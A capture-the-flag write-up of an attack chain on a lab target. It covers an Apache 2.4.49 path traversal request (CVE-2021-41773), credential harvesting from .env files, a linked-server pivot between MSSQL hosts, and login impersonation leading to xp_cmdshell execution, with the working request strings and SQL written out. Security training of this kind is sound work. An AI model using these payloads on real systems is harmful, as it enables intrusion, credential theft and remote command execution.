# NovaCorp Linked Pivot — CTF Writeup

**Target:** `http://3.1.224.56:10100/` — static Apache page; MSSQL on `tcp/10101`
**Flag:** `AJCCBC{n0v4c0rp_p4th_tr4v3rs4l_l1nk3d_mssql_xp_cmdsh3ll_tCGmaZ7LFEezJxsQ}`

## Recon

- Homepage is a static "Internal Inventory Portal". Clues: "Config Root:
  `/opt/webapp/`", "Primary Manifest: `/opt/webapp/app.conf`", "Sync Agent
  Listener `tcp/10101`", "host1-mssql (perimeter)", "Internal Enclave: no
  external ingress".
- Port scan: `22` (SSH), `10100` (Apache), `10101` — which speaks **TDS
  (MSSQL)**, confirmed with `tsql` (`Login failed for user 'sa'`).
- `test-cgi`/`printenv` in `/cgi-bin/` 500 on everything — dead end.

## Step 1 — Apache 2.4.49 path traversal (CVE-2021-41773)

`/icons/` is an Alias; `.%2e` sequences bypass normalization:

```
GET /icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd   → 200, file contents
```

Arbitrary file read as `www-data`.

## Step 2 — Credential loot in `/opt/webapp`

- `app.conf` → `legacy_env_backup = /opt/webapp/.env.legacy`,
  `db_failover_notes = /opt/webapp/db_failover_notes.txt`
- `.env` (the live one):
  `DB_HOST=host1-mssql DB_NAME=InventoryDB DB_USER=novacorp_sync
   DB_PASS=SyncW4r3h0us3!2026`
- `db_failover_notes.txt` has a rotated-out fallback `NovaDR_Failsafe!204` —
  decoy (login fails).
- `.env.legacy` → `novacorp_legacy_ro : LegacySync#2024_Expired` — also dead.
- `svc_backup_id_rsa` — explicitly fake key material.

## Step 3 — MSSQL pivot via linked server

`tsql -H 3.1.224.56 -p 10101 -U novacorp_sync -P 'SyncW4r3h0us3!2026'`:

- Server: MSSQL 2022 Developer on Linux; DBs `InventoryDB`, `ctf_audit`
  (access denied).
- `sys.servers`: `INTERNAL_DB → host2-mssql` (RPC enabled),
  `LEGACY_REPORTING → host1-mssql` (dead/timeout — decoy).
- `InventoryDB` tables: `Warehouses`, `ShipmentManifests`, `SyncEndpoints`,
  `SyncCredentialsArchive` (all creds `REVOKED` — decoys).

`EXEC ('...') AT INTERNAL_DB` lands on host2 (`SecureCoreDB`) as
`svc_warehouse_sync` — db_datareader only; `INSERT` on `CmdQueue` denied.

Recon on host2:

- Tables: `FacilityNodes`, `SecurityClearance`, `SystemMaintenanceLog`,
  `ComplianceAudit`, `CmdQueue`, `CmdOutput` (empty — command-queue pattern).
- `ComplianceAudit` row: `archive_location = /app/flag.txt`.
- `sys.dm_os_enumerate_filesystem('/app','*')` confirms `/app/flag.txt`
  (3404 bytes) — but bulk/file reads are denied; `xp_cmdshell` disabled.

## Step 4 — Impersonation escalation

`sys.server_permissions` on host2:

```
svc_warehouse_sync  IMPERSONATE  →  sql_maint_agent
```

`EXECUTE AS LOGIN='sql_maint_agent'` works. `sql_maint_agent` holds an
`EXECUTE` grant on `xp_cmdshell` in `SecureCoreDB` scope — the database-scoped
call bypasses the disabled server-level `xp_cmdshell`:

```
EXEC ('EXECUTE AS LOGIN=''sql_maint_agent'';
       use SecureCoreDB;
       EXEC dbo.xp_cmdshell ''cat /app/flag.txt''') AT INTERNAL_DB
→ uid=30051(mssql) ... flag debrief + AJCCBC{...}
```

The flag file itself documents the intended chain: Apache traversal →
`.env` creds → linked-server pivot → `IMPERSONATE` → `xp_cmdshell`.

## Dead ends noted

- `sa` password guessing on host1 — no hits.
- `OPENROWSET`/ad-hoc distributed queries — disabled on both servers.
- `xp_fileexist`/`xp_dirtree` — silently return nothing for non-admin.
- `Sysinternals`-style `dm_os_enumerate_filesystem` gives metadata only.
